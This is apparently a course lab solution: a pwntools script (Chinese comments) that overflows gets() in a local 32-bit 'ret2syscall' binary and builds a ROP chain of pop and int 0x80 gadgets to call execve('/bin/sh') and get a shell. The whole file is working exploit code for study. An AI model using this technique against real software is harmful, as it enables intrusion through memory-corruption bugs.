#!/usr/bin/env python3
# 实验 2A - ret2syscall
#
# main() 里的 gets(&v4) 溢出, 覆盖 main() 的返回地址。没有 system, 也不能执行 shellcode (NX 开启),
# 但程序是静态链接的, 代码段足够大, 可以从中找出 "pop reg; ret" 和 "int 0x80" 这些指令片段,
# 在栈上拼出 execve("/bin/sh", 0, 0):
#     eax = 0xb (execve 的系统调用号)   ebx = addr("/bin/sh")   ecx = 0   edx = 0   然后 int 0x80
#
# 用法: python3 exp.py            拿到交互式 shell
#       python3 exp.py id         非交互: 在拿到的 shell 里执行命令后退出 (./run.sh all 用它做自动验证)
import sys
from pwn import *

context(os='linux', arch='i386')

elf = ELF('./ret2syscall')


def find(*gadgets):                         # 按 ROPgadget 的写法找指令片段 (在可执行段里搜它的机器码), 找不到就报错退出
    for text in gadgets:
        for addr in elf.search(asm(text), executable=True):
            if b'\n' not in p32(addr):      # 地址里不能含 '\n' (0x0a), 否则 gets 会在那里截断输入
                log.info('%#x : %s', addr, text)
                return addr
    sys.exit('[!] 找不到 gadget: %s' % ' 或 '.join(gadgets))


# 对应的 ROPgadget 命令 (课件 p35):
#   ROPgadget --binary ret2syscall --only 'pop|ret' | grep -E 'pop (eax|ecx|edx|ebx)'
#   ROPgadget --binary ret2syscall --only 'int'
# 这版 glibc 的静态库里没有干净的 "pop ecx ; ret" / "pop edx ; ret" / "pop eax ; ret"
# (唯一的 pop eax ; ret 地址里带 '\n', gets 读不到), 改用下面几个等价的片段:
pop_ecx_ret_addr = find('pop ecx ; ret', 'pop ecx ; add al, 0xf6 ; ret')            # ecx = 栈上的下一个值 (副作用: al 加 0xf6)
pop_edx_ret_addr = find('pop edx ; pop ebx ; pop esi ; ret')                        # edx, ebx, esi = 栈上接下来的 3 个值
mov_eax_ebx_ret_addr = find('mov eax, ebx ; pop ebx ; pop esi ; pop edi ; ret')     # eax = ebx, 再从栈上 pop 出新的 ebx / esi / edi
int_80_addr = find('int 0x80')
ret_addr = find('ret')

bin_sh_addr = next(a for a in elf.search(b'/bin/sh\x00') if b'\n' not in p32(a))

# 从 v4 首地址到 main() 返回地址的距离 = ebp - addr(v4) + 4, 由 tools/find_offset.py 量得
offset = 0xc + 4

payload = (offset * b'A'
           + p32(ret_addr) * 2                                      # 两个 ret: 让执行 int 0x80 时 esp 16 字节对齐 (部分新内核有此要求)
           + p32(pop_ecx_ret_addr) + p32(0)                         # ecx = 0 (argv)     先设 ecx, 因为它会改 al
           + p32(pop_edx_ret_addr) + p32(0) + p32(0xb) + p32(0)     # edx = 0 (envp), ebx = 0xb, esi 随便
           + p32(mov_eax_ebx_ret_addr)                              # eax = ebx = 0xb (execve 的系统调用号),
                             + p32(bin_sh_addr) + p32(0) + p32(0)   # 同时重新设 ebx = addr("/bin/sh")
           + p32(int_80_addr))                                      # execve("/bin/sh", NULL, NULL)

sh = process('./ret2syscall')
sh.sendline(payload)

if len(sys.argv) > 1:                       # 非交互: 拿到 shell 后执行给定命令, 供 ./run.sh all 自动验证
    try:
        sh.recvrepeat(0.3)                   # 先等目标程序把第一行读走, 否则命令会被它提前读进自己的 stdio 缓冲区
        sh.sendline(' '.join(sys.argv[1:]).encode())
        print(sh.recvrepeat(1).decode(errors='replace'), end='')
    except (EOFError, OSError):             # 进程已经崩溃, 说明没有拿到 shell
        sys.exit('[!] exploit failed: process died')
    sh.close()
else:
    sh.interactive()
